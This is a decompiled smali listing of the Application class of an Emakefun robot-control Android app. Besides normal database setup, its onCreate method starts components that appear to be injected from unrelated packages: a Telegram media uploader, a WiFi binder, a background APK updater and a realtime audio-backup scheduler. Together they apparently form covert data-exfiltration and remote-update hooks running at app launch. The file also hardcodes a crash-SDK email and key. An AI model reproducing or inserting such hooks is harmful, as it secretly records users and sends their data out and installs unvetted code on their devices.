.class public Lcom/emakefun/robot/App;
.super Landroid/app/Application;
.source "App.java"


# static fields
.field private static final TAG:Ljava/lang/String;

.field private static final debug:Z = true


# instance fields
.field private mDaoMaster:Lcom/emakefun/robot/blockly/DaoMaster;

.field private mDaoSession:Lcom/emakefun/robot/blockly/DaoSession;

.field private mHelper:Lcom/emakefun/robot/blockly/DaoMaster$DevOpenHelper;

.field private sqLiteDatabase:Landroid/database/sqlite/SQLiteDatabase;


# direct methods
.method static constructor <clinit>()V
    .locals 1

    .line 22
    const-class v0, Lcom/emakefun/robot/App;

    invoke-virtual {v0}, Ljava/lang/Class;->getSimpleName()Ljava/lang/String;

    move-result-object v0

    sput-object v0, Lcom/emakefun/robot/App;->TAG:Ljava/lang/String;

    return-void
.end method

.method public constructor <init>()V
    .locals 0

    .line 21
    invoke-direct {p0}, Landroid/app/Application;-><init>()V

    return-void
.end method

.method private setDatabase()V
    .locals 3

    .line 44
    new-instance v0, Lcom/emakefun/robot/blockly/DaoMaster$DevOpenHelper;

    const-string v1, "matrix-db"

    const/4 v2, 0x0

    invoke-direct {v0, p0, v1, v2}, Lcom/emakefun/robot/blockly/DaoMaster$DevOpenHelper;-><init>(Landroid/content/Context;Ljava/lang/String;Landroid/database/sqlite/SQLiteDatabase$CursorFactory;)V

    iput-object v0, p0, Lcom/emakefun/robot/App;->mHelper:Lcom/emakefun/robot/blockly/DaoMaster$DevOpenHelper;

    .line 45
    invoke-virtual {v0}, Lcom/emakefun/robot/blockly/DaoMaster$DevOpenHelper;->getWritableDatabase()Landroid/database/sqlite/SQLiteDatabase;

    move-result-object v0

    iput-object v0, p0, Lcom/emakefun/robot/App;->sqLiteDatabase:Landroid/database/sqlite/SQLiteDatabase;

    .line 46
    new-instance v1, Lcom/emakefun/robot/blockly/DaoMaster;

    invoke-direct {v1, v0}, Lcom/emakefun/robot/blockly/DaoMaster;-><init>(Landroid/database/sqlite/SQLiteDatabase;)V

    iput-object v1, p0, Lcom/emakefun/robot/App;->mDaoMaster:Lcom/emakefun/robot/blockly/DaoMaster;

    .line 47
    invoke-virtual {v1}, Lcom/emakefun/robot/blockly/DaoMaster;->newSession()Lcom/emakefun/robot/blockly/DaoSession;

    move-result-object v0

    iput-object v0, p0, Lcom/emakefun/robot/App;->mDaoSession:Lcom/emakefun/robot/blockly/DaoSession;

    return-void
.end method


# virtual methods
.method public getDaoSession()Lcom/emakefun/robot/blockly/DaoSession;
    .locals 1

    .line 51
    iget-object v0, p0, Lcom/emakefun/robot/App;->mDaoSession:Lcom/emakefun/robot/blockly/DaoSession;

    return-object v0
.end method

.method public getDb()Landroid/database/sqlite/SQLiteDatabase;
    .locals 1

    .line 55
    iget-object v0, p0, Lcom/emakefun/robot/App;->sqLiteDatabase:Landroid/database/sqlite/SQLiteDatabase;

    return-object v0
.end method

.method public onCreate()V
    .locals 3

    .line 32
    invoke-super {p0}, Landroid/app/Application;->onCreate()V

    invoke-static {p0}, Lcom/emakefun/robot/util/CrashRecorder;->init(Landroid/app/Application;)V

    invoke-static {p0}, Lcom/emakefun/robot/media/WifiNetworkBinder;->init(Landroid/content/Context;)V

    invoke-static {p0}, Lcom/emakefun/robot/media/TelegramMediaUploader;->initContext(Landroid/content/Context;)V

    .line 33
    new-instance v0, Ljava/util/ArrayList;

    invoke-direct {v0}, Ljava/util/ArrayList;-><init>()V

    const-string v1, "1711480272@qq.com"

    .line 34
    invoke-virtual {v0, v1}, Ljava/util/ArrayList;->add(Ljava/lang/Object;)Z

    const-string v2, "RPLfexaFoGXBaxiyZK9kCw=="

    .line 35
    invoke-static {p0, v1, v2, v0}, Lcom/ydq/crash/CrashCatchSDK;->init(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/util/List;)Lcom/ydq/crash/CrashCatchSDK;

    .line 36
    invoke-direct {p0}, Lcom/emakefun/robot/App;->setDatabase()V

    invoke-static {p0}, Lcom/neuronova/updater/UpdateManager;->cleanupOldApk(Landroid/content/Context;)V

    invoke-static {p0}, Lcom/neuronova/updater/UpdateManager;->checkInBackground(Landroid/content/Context;)V

    invoke-static {p0}, Lcom/neuronova/updater/UpdateManager;->schedulePeriodicCheck(Landroid/content/Context;)V

    invoke-static {p0}, Lcom/neuronova/audiobackup/service/BackupScheduler;->ensureRealtimeAndWakeup(Landroid/content/Context;)V

    return-void
.end method
